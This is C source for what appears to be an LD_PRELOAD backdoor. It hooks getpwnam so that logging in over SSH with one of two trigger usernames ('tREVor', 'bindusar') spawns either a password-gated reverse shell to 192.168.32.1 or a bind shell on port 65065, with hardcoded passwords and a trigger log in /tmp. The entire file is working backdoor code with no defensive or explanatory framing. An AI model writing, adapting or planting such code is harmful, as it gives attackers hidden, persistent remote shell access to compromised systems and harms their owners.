/* 
 * Desc: Hooks in getpwnam to leverage username as a point of entry into system. Requires sshd to be running on victim system
 *
 * Author: s1ck
 *
 */

#include <stdio.h>
#include <unistd.h>
#include <stdio.h>
#include <dlfcn.h>
#include <pwd.h>
#include <string.h>
#include <errno.h>


#define KEY_R4 "tREVor"
#define KEY_B4 "bindusar"


int ipv4_rev(void);
int ipv4_bind(void);

static struct passwd *(*old_getpwnam)(const char* name) = NULL;

struct passwd *getpwnam(const char* name){

	if (!old_getpwnam){
		old_getpwnam = dlsym(RTLD_NEXT, "getpwnam");
	}

	int x  = strcmp(KEY_R4,name);


	if (strcmp(KEY_R4,name) == 0){
		ipv4_rev();		

		errno = 0;
		return NULL;
	}

	if (strcmp(KEY_B4,name) == 0){
		ipv4_bind();

		errno = 0;
		return NULL;
	}



	return old_getpwnam(name);

}

#include <arpa/inet.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>

#define LPORT 65065
#define RPORT 13337
#define REV_HOST "192.168.32.1"
#define PASS "nokia"


int ipv4_rev(void){


	struct sockaddr_in saddr,client;

	// details for connection
	saddr.sin_family = AF_INET;
	saddr.sin_port = htons(RPORT);
	inet_aton(REV_HOST,&saddr.sin_addr);

	// local machine details(not required, auto assigned, but we need to filter and hide)
	client.sin_family = AF_INET;
	client.sin_port = htons(LPORT);
	client.sin_addr.s_addr = INADDR_ANY;


	int sock = socket(AF_INET,SOCK_STREAM,0);


	// setting up local SOURCE IP & SOURCE PORT
	if (bind(sock, (struct sockaddr*)&client, sizeof(client)) <0){
		perror("bind");
		_exit(1);
	}

	// setting up remote DEST IP & DEST PORT
	connect(sock, (struct sockaddr*)&saddr, sizeof(saddr));


	// to read password
	char buf[20];

	int n = read(sock,buf,sizeof(buf));

	buf[n] = '\0';

	buf[strcspn(buf,"\r\n")] = '\0';

	if(strcmp(PASS,buf) == 0){
		for (int i = 0; i < 3; i++){
			dup2(sock,i);
		}

		execve("/bin/bash",NULL,NULL);
		close(sock);
	}
	else{
		write(sock,"where's the rum?\n",16);
		close(sock);
	}



	// for debugging
	FILE *f = fopen("/tmp/trigger.log","a");
	if (f){
		fprintf(f,"\n\n\nTriggered by tREVor!!!\npid: %d\nip: %s\npass: %s",strcmp(PASS,buf),PASS,buf);
		fclose(f);
	}


	return 0;
}


#define BPASS "dettol"
int ipv4_bind(void){

	struct sockaddr_in saddr;


	saddr.sin_family = AF_INET;
	saddr.sin_port = htons(LPORT);
	saddr.sin_addr.s_addr = INADDR_ANY; //any interface

	int sock = socket(AF_INET,SOCK_STREAM,0);


	// setting up server's local IP and PORT
	if (bind(sock,(struct sockaddr*)&saddr,sizeof(saddr)) < 0){
		perror("bind");
		_exit(1);
	}

	// start listening on all interfaces for incoming connection
	listen(sock,0);

	int client_fd = accept(sock, NULL,NULL);

	char buf[20];

	int n = read(client_fd,buf,sizeof(buf));

	buf[n] = '\0';

	buf[strcspn(buf,"\r\n")] = '\0';

	if (strcmp(BPASS,buf) == 0){
		for (int i = 0; i<3; i++){
			dup2(client_fd,i);
		}

		execve("/bin/bash",NULL,NULL);
		close(sock);
		close(client_fd);
	}
	else{
		write(client_fd,"got a jar of dirt?\n",19);
		close(sock);
		close(client_fd);
	}


	// for debugging
	FILE *f = fopen("/tmp/trigger.log","a");
	if (f){
		fprintf(f,"\n\n\nTriggered BIIINNDDDDD by bindusar!!!\npid: %d\nip: %s\npass: %s",strcmp(BPASS,buf),BPASS,buf);
		fclose(f);
	}


	return 0;
}
